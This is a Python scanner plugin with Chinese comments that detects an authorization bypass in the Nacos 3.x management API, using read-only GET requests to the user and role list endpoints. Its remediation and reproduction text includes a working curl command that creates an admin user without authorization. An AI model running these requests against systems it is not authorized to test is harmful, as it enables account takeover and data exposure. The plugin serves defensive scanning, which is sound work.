# -*- coding: utf-8 -*-
"""QVD-2026-59388：Nacos 3.x 管理 API 鉴权绕过（未授权读取用户/角色列表）

漏洞
====
Nacos 3.0.0–3.2.3 的默认认证插件中，UserControllerV3 / RoleControllerV3 /
PermissionControllerV3 的 @Secured 注解**漏写 apiType**，导致鉴权作用域错配：
本应要求 ADMIN_API 的管理接口被按 OPEN_API 处理，匿名请求即可读取用户、角色、
权限列表，甚至可未授权创建管理员（POST /v3/auth/user）。

安全边界
========
本插件**只做只读探测**：
  - GET /v3/auth/user/list?pageNo=1&pageSize=1
  - GET /v3/auth/role/list?pageNo=1&pageSize=1
绝不调用 create/delete/update 接口，不创建用户、不改配置。

判定
====
  漏洞版：HTTP 200 + Nacos Result 分页 JSON（code=0/200，data.pageItems 存在）
  修复版（3.2.4+）：401/403 或 {"code":403,...} 鉴权错误
  端点不存在（<3.0 / 非 Nacos）：404 → UNKNOWN（不能据此判安全）
"""

from __future__ import annotations

import json

from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult, UnknownReason
from core.http import join_url
from lib.colors import no, ok
from lib.output import emit
from plugins.base import PluginBase

# Nacos 3.x 控制台常见两种部署：根路径（8080 控制台）与 /nacos 前缀（旧版/网关）
USER_LIST_PATHS = ("/v3/auth/user/list", "/nacos/v3/auth/user/list")
ROLE_LIST_PATHS = ("/v3/auth/role/list", "/nacos/v3/auth/role/list")
DENIED_HINTS = ("401", "403", "unauthorized", "forbidden", "authorization failed", "token invalid", "no permission")


def _parse_json(text):
    try:
        return json.loads(text or "")
    except (ValueError, TypeError):
        return None


def _is_denied(resp) -> bool:
    """401/403 或 Nacos 鉴权错误 JSON：视为已启用鉴权（SAFE 侧证据）"""
    if getattr(resp, "status_code", 0) in (401, 403):
        return True
    body = _parse_json(getattr(resp, "text", ""))
    if isinstance(body, dict):
        code = body.get("code")
        if code in (401, 403):
            return True
        text = json.dumps(body, ensure_ascii=False).lower()
        return any(h in text for h in ("authorization failed", "token invalid", "no permission", "unauthorized"))
    text = (getattr(resp, "text", "") or "").lower()
    return any(h in text for h in DENIED_HINTS)


def _page_items(resp):
    """从 Nacos Result<Page<T>> 中取出 data.pageItems；形态不符返回 None"""
    if getattr(resp, "status_code", 0) != 200:
        return None
    body = _parse_json(getattr(resp, "text", ""))
    if not isinstance(body, dict):
        return None
    # 兼容 code=0（Nacos 3.x Result）与 code=200；鉴权错误已在前置判定排除
    if body.get("code") not in (0, 200):
        return None
    data = body.get("data")
    if not isinstance(data, dict):
        return None
    items = data.get("pageItems")
    if items is None:
        items = data.get("pageNumbers")  # 旧分页字段兜底
    if not isinstance(items, list):
        return None
    # 分页字段存在即说明请求进入了业务层（未鉴权）；空列表也可能只是没有数据，
    # 但用户列表至少有 admin，判据仍要求结构合法
    return items


class NacosV3AuthBypassPlugin(PluginBase):
    name = "Nacos 3.x 管理 API 鉴权绕过"
    cve = "QVD-2026-59388"
    cve_published = "2026-09-01"
    source = "奇安信 QVD（无 CVE 编号）"
    severity = "high"
    category = "vuln"
    affected_versions = ">=3.0.0,<=3.2.3"
    cvss_vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"
    compliance = "等保2.0:8.1.4;OWASP:A01:2021"
    vuln_type = "auth"
    description = (
        "Nacos 3.0.0–3.2.3 默认认证插件 UserControllerV3/RoleControllerV3/PermissionControllerV3 "
        "的 @Secured 缺少 apiType，匿名请求可读取用户/角色/权限列表，甚至未授权创建管理员"
    )
    fix = "升级 Nacos 至 3.2.4+；开启并收紧鉴权；管理端口仅内网可达"
    fix_detail = (
        "【升级方案】升级 Nacos 至 3.2.4 或更高版本（官方已为 v3 auth 控制器补 apiType）\n"
        "【配置加固】启用鉴权并修改默认 token 密钥：\n"
        "  nacos.core.auth.enabled=true\n"
        "  nacos.core.auth.plugin.nacos.token.secret.key=<自定义 Base64 密钥，至少 32 字节>\n"
        "【网络隔离】8848/8080 管理端口仅允许内网访问\n"
        "【排查】检查是否已被创建陌生用户/角色：GET /v3/auth/user/list、/v3/auth/role/list\n"
        "【合规】OWASP A01:2021 失效的访问控制；等保 2.0 8.1.4"
    )
    reproduce = (
        "# 未授权读取用户列表（只读，不创建用户）：\n"
        'curl -i "http://target:8080/v3/auth/user/list?pageNo=1&pageSize=10"\n'
        'curl -i "http://target:8080/v3/auth/role/list?pageNo=1&pageSize=10"\n'
        '# 预期（漏洞版）：HTTP 200 + {"code":0,"data":{"pageItems":[...]}}\n'
        '# 预期（修复版）：HTTP 401/403 或 {"code":403,...}\n'
        "\n"
        "# 未授权创建管理员（仅人工验证，勿在扫描中自动执行）：\n"
        'curl -X POST "http://target:8080/v3/auth/user" -d "username=test&password=Test@123"'
    )

    def verify(self, target, session):
        last_url = join_url(target, USER_LIST_PATHS[0])
        got_response = False
        denied_seen = False
        errors = []

        for path in USER_LIST_PATHS + ROLE_LIST_PATHS:
            url = join_url(target, path + "?pageNo=1&pageSize=1")
            last_url = url
            try:
                resp = session.get(url)
            except Exception as e:  # 网络异常：继续尝试其余候选，最后再判 UNKNOWN
                errors.append(f"{path}: {e}")
                continue
            got_response = True
            items = _page_items(resp)
            if items is not None:
                kind = "用户" if "user" in path else "角色"
                names = []
                for item in items[:5]:
                    if isinstance(item, dict):
                        value = item.get("username") or item.get("role") or item.get("name")
                        if value:
                            names.append(str(value))
                count = len(items)
                emit(ok(f"存在 Nacos 3.x 管理 API 鉴权绕过（未授权读取{kind}列表）"))
                return ScanResult(
                    kind="vuln",
                    name=self.name,
                    severity=self.severity,
                    status=STATUS_CONFIRMED,
                    url=url,
                    evidence=(
                        f"匿名 GET {path} 返回 HTTP 200 + Nacos 分页 JSON（{kind}条目 {count} 条"
                        + (f"，样例：{'、'.join(names[:3])}" if names else "")
                        + "）；该接口在 3.2.4+ 应要求 ADMIN_API 鉴权"
                    ),
                    fix=self.fix,
                    extra={
                        "vuln_type": "auth",
                        "plugin_name": "nacos_v3_auth_bypass",
                        "cve": self.cve,
                        "kind": kind,
                        "count": count,
                    },
                )
            if _is_denied(resp):
                denied_seen = True

        if not got_response:
            emit(no("Nacos 3.x 管理 API 鉴权绕过（网络异常）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="候选接口均请求失败：" + "；".join(errors[:2]),
                unknown_reason=UnknownReason.UNREACHABLE.value,
            )
        if denied_seen:
            emit(no("不存在 Nacos 3.x 管理 API 鉴权绕过"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_SAFE,
                url=last_url,
                evidence="Nacos v3 auth 接口返回 401/403 鉴权错误，未发现匿名可读的管理 API",
            )
        emit(no("Nacos 3.x 管理 API 鉴权绕过（端点未暴露）"))
        return ScanResult(
            kind="info",
            name=self.name,
            status=STATUS_UNKNOWN,
            url=last_url,
            evidence="候选 /v3/auth/{user,role}/list 均非 200 分页 JSON，也未出现明确鉴权拒绝，无法判定",
            unknown_reason=UnknownReason.ENDPOINT_ABSENT.value,
        )
